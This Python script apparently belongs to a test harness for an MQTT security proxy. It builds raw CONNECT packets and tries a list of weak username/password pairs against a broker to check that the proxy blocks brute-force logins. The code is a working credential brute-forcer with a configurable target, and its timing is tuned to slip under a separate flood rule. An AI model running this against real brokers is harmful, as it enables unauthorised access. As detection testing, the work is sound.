"""Auth brute-force attack — sends repeated CONNECT packets with wrong
credentials.  The proxy detects auth failures by inspecting CONNACK
return codes from the broker.

Threshold: 3 failures per 60s — after 3 bad attempts the proxy cuts the
connection.

NOTE: Mosquitto must have authentication enabled for this to trigger.
      With allow_anonymous=true every CONNECT succeeds (CONNACK rc=0)
      and the proxy never sees a failure.  To enable auth:

        # broker/mosquitto.conf
        listener 1883 0.0.0.0
        allow_anonymous false
        password_file /mosquitto/config/passwd

      Then create a password file:
        docker exec mqtt-broker mosquitto_passwd -c /mosquitto/config/passwd admin
        (enter password "admin")
        docker restart mqtt-broker

Usage:  python brute_force.py [count] [target_host] [target_port]
"""

import os
import socket
import struct
import sys
import time

TARGET = os.environ.get("PROXY_HOST", "localhost")
PORT = int(os.environ.get("PROXY_PORT", "1884"))
COUNT = 8

# Credentials to try — all wrong except possibly the last
ATTEMPTS = [
    ("admin", "wrong1"),
    ("admin", "wrong2"),
    ("admin", "wrong3"),
    ("root", "toor"),
    ("user", "pass123"),
    ("admin", "password"),
    ("mqtt", "mqtt"),
    ("test", "test"),
]


def mqtt_utf8(s: str) -> bytes:
    b = s.encode("utf-8")
    return struct.pack("!H", len(b)) + b


def encode_remaining_length(length: int) -> bytes:
    out = bytearray()
    while True:
        byte = length % 128
        length //= 128
        if length > 0:
            byte |= 0x80
        out.append(byte)
        if length == 0:
            break
    return bytes(out)


def build_connect_with_auth(client_id: str, username: str, password: str) -> bytes:
    var_header = mqtt_utf8("MQTT")          # protocol name
    var_header += bytes([4])                # protocol level
    var_header += bytes([0xC2])             # flags: username + password + clean session
    var_header += struct.pack("!H", 60)     # keep alive

    payload = mqtt_utf8(client_id)
    payload += mqtt_utf8(username)
    pw_bytes = password.encode("utf-8")
    payload += struct.pack("!H", len(pw_bytes)) + pw_bytes

    body = var_header + payload
    return bytes([0x10]) + encode_remaining_length(len(body)) + body


CONNACK_CODES = {
    0: "Connection Accepted",
    1: "Unacceptable Protocol Version",
    2: "Identifier Rejected",
    3: "Server Unavailable",
    4: "Bad Username or Password",
    5: "Not Authorized",
}


def main():
    count = int(sys.argv[1]) if len(sys.argv) > 1 else COUNT
    target = sys.argv[2] if len(sys.argv) > 2 else TARGET
    port = int(sys.argv[3]) if len(sys.argv) > 3 else PORT

    attempts = ATTEMPTS[:count]

    print(f"=== Auth Brute-Force Attack ===")
    print(f"Target: {target}:{port}")
    print(f"Attempting {len(attempts)} username/password combinations")
    print(f"(Proxy threshold: 3 failures per 60s)")
    print()

    accepted = 0
    rejected = 0
    blocked = 0

    for i, (user, pw) in enumerate(attempts):
        client_id = f"brute-{i}"
        print(f"  [{i:2d}] Trying {user}:{pw} ... ", end="", flush=True)

        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            sock.connect((target, port))
            sock.sendall(build_connect_with_auth(client_id, user, pw))

            try:
                resp = sock.recv(4)
                if len(resp) >= 4 and resp[0] == 0x20:
                    rc = resp[3]
                    desc = CONNACK_CODES.get(rc, f"Unknown ({rc})")
                    if rc == 0:
                        print(f"CONNACK rc=0 ({desc})")
                        accepted += 1
                    else:
                        print(f"CONNACK rc={rc} ({desc})")
                        rejected += 1
                elif len(resp) == 0:
                    print("connection closed (proxy blocked)")
                    blocked += 1
                else:
                    print(f"unexpected response: {resp.hex()}")
                    blocked += 1
            except socket.timeout:
                print("timeout (CONNECT packet likely dropped)")
                blocked += 1

            sock.close()
        except ConnectionRefusedError:
            print("connection refused (proxy may have banned this IP)")
            blocked += 1
        except ConnectionResetError:
            print("connection reset (proxy closed)")
            blocked += 1
        except Exception as e:
            print(f"error: {e}")
            blocked += 1

        # Space out attempts to stay under the CONNECT flood threshold
        # (default 5 per 10s).  We want the auth brute-force rule to fire,
        # not the connect flood rule.
        time.sleep(2.5)

    print()
    print(f"=== Results ===")
    print(f"  Accepted (rc=0):  {accepted}")
    print(f"  Rejected (rc!=0): {rejected}")
    print(f"  Blocked by proxy: {blocked}")
    print(f"  Total attempts:   {len(attempts)}")
    if accepted == len(attempts):
        print()
        print("  NOTE: All connects accepted — broker likely has allow_anonymous=true.")
        print("  Enable authentication on the broker to test brute-force detection.")
        print("  See script header for instructions.")


if __name__ == "__main__":
    main()
